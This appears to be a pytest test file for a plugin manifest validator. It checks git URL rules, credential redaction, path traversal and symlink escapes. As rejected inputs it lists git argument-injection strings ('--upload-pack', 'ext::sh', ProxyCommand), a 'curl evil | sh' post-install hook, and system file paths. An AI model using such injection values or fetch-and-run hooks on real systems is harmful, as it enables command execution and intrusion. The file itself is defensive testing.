"""Unit tests for zima.plugins.manifest (A1: validation, symlinks, URLs, TOML deps)."""

from __future__ import annotations

import builtins
from pathlib import Path

import pytest

from zima.plugins.manifest import (
    MANIFEST_FILENAME,
    PLUGIN_API_VERSION,
    PLUGIN_KIND_HEADER,
    parse_plugin_manifest,
    pyproject_has_dependencies,
    redact_git_url,
    resolve_safe_relative_path,
    scan_escaping_symlinks,
    validate_git_source_url,
    validate_plugin_manifest,
    validate_plugin_name,
)


def _valid_pull_python_dict(**spec_overrides) -> dict:
    spec = {
        "kind": "pull-source",
        "runtime": "python",
        "entrypoint": "src/plugin.py",
        "timeoutSeconds": 20,
        "maxOutputBytes": 2_000_000,
        "requiredEnv": ["JIRA_API_TOKEN"],
        "optionalEnv": ["JIRA_BASE_URL"],
    }
    spec.update(spec_overrides)
    return {
        "apiVersion": PLUGIN_API_VERSION,
        "kind": PLUGIN_KIND_HEADER,
        "metadata": {
            "code": "jira-ops",
            "name": "Jira Ops",
            "version": "1.0.0",
            "description": "Internal Jira poller",
        },
        "spec": spec,
    }


class TestPluginNameValidation:
    @pytest.mark.parametrize("name", ["jira-ops", "a", "feishu-bot-2", "corp99"])
    def test_valid_names(self, name: str) -> None:
        ok, err = validate_plugin_name(name)
        assert ok is True
        assert err == ""

    @pytest.mark.parametrize(
        "name",
        [
            "",
            "1starts-with-digit",
            "UpperCase",
            "-leading",
            "trailing-",
            "has_underscore",
            "../escape",
            "a" * 65,
            "github",
            "generic-webhook",
            "file-jsonl",
            "webhook",
        ],
    )
    def test_invalid_or_reserved_names(self, name: str) -> None:
        ok, err = validate_plugin_name(name)
        assert ok is False
        assert err


class TestGitUrlValidation:
    @pytest.mark.parametrize(
        "url",
        [
            "git@gitlab.corp.internal:team/zima-plugin-jira.git",
            "ssh://git@gitlab.corp.internal:2222/team/zima-plugin-jira.git",
            "https://gitlab.corp.internal/team/zima-plugin-jira.git",
            "http://gitlab.corp.internal/team/repo.git",
            "file:///tmp/bare-repo.git",
            "/tmp/local-plugin-repo",
            "C:\\repos\\zima-plugin-jira",
        ],
    )
    def test_allowed_urls(self, url: str) -> None:
        ok, err = validate_git_source_url(url)
        assert ok is True, f"unexpected error for {url}: {err}"

    @pytest.mark.parametrize(
        "url",
        [
            "",
            "  https://gitlab.corp.internal/a/b.git  ",
            "--upload-pack=evil",
            "ext::sh -c evil",
            "https://user:secret@gitlab.corp.internal/team/repo.git",
            "https://glpat-token@gitlab.corp.internal/team/repo.git",
            "http://alice@gitlab.corp.internal/team/repo.git",
            "ssh://git:password@gitlab.corp.internal/team/repo.git",
            "ssh://-oProxyCommand=evil@gitlab.corp.internal/team/repo.git",
            "ssh://git@-oProxyCommand=evil/team/repo.git",
            "git@-evil:team/repo.git",
            "-user@gitlab.corp.internal:team/repo.git",
            "git://user:secret@gitlab.corp.internal/team/repo.git",
            "file://user:secret@localhost/tmp/repo",
            "https://[::1/team/repo.git",
            "https://gitlab.corp.internal:notaport/team/repo.git",
            "user:pass@gitlab.corp.internal:team/repo.git",
            "ftp://gitlab.corp.internal/team/repo.git",
            "https://gitlab.corp.internal/",
            "https://gitlab.corp.internal/team/repo.git\nevil",
        ],
    )
    def test_rejected_urls(self, url: str) -> None:
        ok, err = validate_git_source_url(url)
        assert ok is False, f"expected rejection for {url}"
        assert err

    def test_redact_git_url(self) -> None:
        assert (
            redact_git_url("https://alice:s3cr3t@gitlab.corp/team/repo.git")
            == "https://[REDACTED]@gitlab.corp/team/repo.git"
        )
        assert redact_git_url("git@gitlab.corp:team/repo.git") == "git@gitlab.corp:team/repo.git"
        stderr_line = "fatal: Authentication failed for 'https://oauth2:glpat-secret@gitlab.corp:bad/repo.git/'"
        redacted = redact_git_url(stderr_line)
        assert "glpat-secret" not in redacted
        assert "https://[REDACTED]@gitlab.corp:bad/repo.git/" in redacted


class TestManifestValidation:
    def test_valid_manifest_with_repo_files(self, tmp_path: Path) -> None:
        (tmp_path / "src").mkdir()
        (tmp_path / "src" / "plugin.py").write_text("print('ok')\n", encoding="utf-8")
        manifest = parse_plugin_manifest(_valid_pull_python_dict())
        assert (
            validate_plugin_manifest(manifest, repo_root=tmp_path, require_installable=True) == []
        )

    def test_rejects_post_install_hooks(self) -> None:
        raw = _valid_pull_python_dict(postInstall="curl evil | sh")
        manifest = parse_plugin_manifest(raw)
        errors = validate_plugin_manifest(manifest)
        assert any("forbidden" in e.lower() and "postInstall" in e for e in errors)

    def test_action_provider_reserved_schema_vs_installable(self) -> None:
        raw = _valid_pull_python_dict(kind="action-provider")
        manifest = parse_plugin_manifest(raw)
        assert validate_plugin_manifest(manifest, require_installable=False) == []
        install_errors = validate_plugin_manifest(manifest, require_installable=True)
        assert any("reserved" in e.lower() for e in install_errors)

    def test_rejects_forbidden_env_vars_and_overlap(self) -> None:
        for bad_var in (
            "ZIMA_WEBHOOK_SECRET",
            "ZIMA_THREAD_KEY",
            "ZIMA_MANDATE_ID",
            "ZIMA_POLL_CURSOR",
        ):
            raw = _valid_pull_python_dict(requiredEnv=[bad_var])
            errors = validate_plugin_manifest(parse_plugin_manifest(raw))
            assert any(bad_var in e for e in errors)

        raw_overlap = _valid_pull_python_dict(requiredEnv=["SAME_VAR"], optionalEnv=["SAME_VAR"])
        errors_overlap = validate_plugin_manifest(parse_plugin_manifest(raw_overlap))
        assert any("both requiredEnv and optionalEnv" in e for e in errors_overlap)

    def test_push_timeout_and_bytes_bounds(self) -> None:
        raw = _valid_pull_python_dict(
            kind="push-source", timeoutSeconds=60, maxOutputBytes=10_000_000
        )
        errors = validate_plugin_manifest(parse_plugin_manifest(raw))
        assert any("timeoutSeconds" in e for e in errors)
        assert any("maxOutputBytes" in e for e in errors)

    def test_cli_runtime_rejects_absolute_command_and_entrypoint(self) -> None:
        for bad_exe in ("/usr/bin/python3", "C:\\Windows\\cmd.exe", "C:evil.exe"):
            raw = _valid_pull_python_dict(
                runtime="cli",
                entrypoint="src/plugin.py",
                command=[bad_exe, "src/plugin.py"],
            )
            errors = validate_plugin_manifest(parse_plugin_manifest(raw))
            assert any("absolute paths are forbidden" in e.lower() for e in errors)
            assert any("entrypoint cannot be set" in e for e in errors)

    def test_resolve_safe_relative_path_blocks_traversal_and_venv(self, tmp_path: Path) -> None:
        (tmp_path / "src").mkdir()
        (tmp_path / "src" / "a.py").write_text("", encoding="utf-8")
        assert (
            resolve_safe_relative_path(tmp_path, "src/a.py")
            == (tmp_path / "src" / "a.py").resolve()
        )

        # Internal symlinks into .git or .venv must be blocked after resolution too.
        (tmp_path / ".git").mkdir()
        (tmp_path / ".git" / "HEAD").write_text("ref: refs/heads/main\n", encoding="utf-8")
        (tmp_path / "src" / "sneaky_git.py").symlink_to(tmp_path / ".git" / "HEAD")
        with pytest.raises(ValueError, match=r"\.git"):
            resolve_safe_relative_path(tmp_path, "src/sneaky_git.py")

        (tmp_path / ".venv" / "bin").mkdir(parents=True)
        (tmp_path / ".venv" / "bin" / "tool.py").write_text("", encoding="utf-8")
        (tmp_path / "src" / "sneaky_venv.py").symlink_to(tmp_path / ".venv" / "bin" / "tool.py")
        with pytest.raises(ValueError, match=r"\.venv"):
            resolve_safe_relative_path(tmp_path, "src/sneaky_venv.py", forbid_venv=True)

        for bad in (
            "../outside.py",
            "/etc/passwd",
            "C:\\Windows\\cmd.exe",
            "C:evil.exe",
            ".venv/bin/python",
            ".git/config",
        ):
            with pytest.raises(ValueError):
                resolve_safe_relative_path(tmp_path, bad)


class TestSymlinkScanning:
    def test_dual_mode_symlink_scan_staging_vs_post_install(self, tmp_path: Path) -> None:
        outside = tmp_path.parent / f"outside-{tmp_path.name}.txt"
        outside.write_text("secret", encoding="utf-8")
        try:
            repo = tmp_path / "plugin"
            repo.mkdir()
            (repo / ".git").mkdir()
            (repo / ".venv" / "bin").mkdir(parents=True)
            (repo / "src").mkdir()
            (repo / "src" / "ok.py").write_text("", encoding="utf-8")
            (repo / "src" / "ok_link.py").symlink_to(repo / "src" / "ok.py")
            # Simulate host-python symlink inside .venv
            (repo / ".venv" / "bin" / "python").symlink_to(outside)

            # Staging scan skips only .git -> catches .venv escaping symlink!
            staging_errors = scan_escaping_symlinks(repo, skip_dirs=frozenset({".git"}))
            assert any(".venv/bin/python" in e for e in staging_errors)

            # Post-install scan skips .git and .venv -> passes!
            post_errors = scan_escaping_symlinks(repo, skip_dirs=frozenset({".git", ".venv"}))
            assert post_errors == []

            # Escaping symlink outside .venv AND nested src/.venv/leak are both caught!
            (repo / "src" / "escape.py").symlink_to(outside)
            (repo / "src" / ".venv").mkdir()
            (repo / "src" / ".venv" / "nested_leak.py").symlink_to(outside)
            post_errors2 = scan_escaping_symlinks(repo, skip_dirs=frozenset({".git", ".venv"}))
            assert any("src/escape.py" in e for e in post_errors2)
            assert any("src/.venv/nested_leak.py" in e for e in post_errors2)
        finally:
            outside.unlink(missing_ok=True)


class TestPyprojectDependenciesDetection:
    def test_detects_empty_and_non_empty_deps_both_engines(
        self, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        with_deps = """
[project]
name = "demo"
dependencies = [
  # comment inside list
  "requests>=2.32",
]
"""
        without_deps = """
[project]
name = "demo"
# dependencies = ["commented-out"]
dependencies = []

[tool.other]
dependencies = ["not-project"]
"""
        # Native (tomllib on 3.11+)
        assert pyproject_has_dependencies(with_deps) is True
        assert pyproject_has_dependencies(without_deps) is False

        # Force Python 3.10 fallback path by hiding tomllib
        real_import = builtins.__import__

        def _hide_tomllib(name, *args, **kwargs):
            if name == "tomllib":
                raise ImportError("simulated py310")
            return real_import(name, *args, **kwargs)

        monkeypatch.setattr(builtins, "__import__", _hide_tomllib)
        assert pyproject_has_dependencies(with_deps) is True
        assert pyproject_has_dependencies(without_deps) is False
        assert MANIFEST_FILENAME == "zima-plugin.yaml"
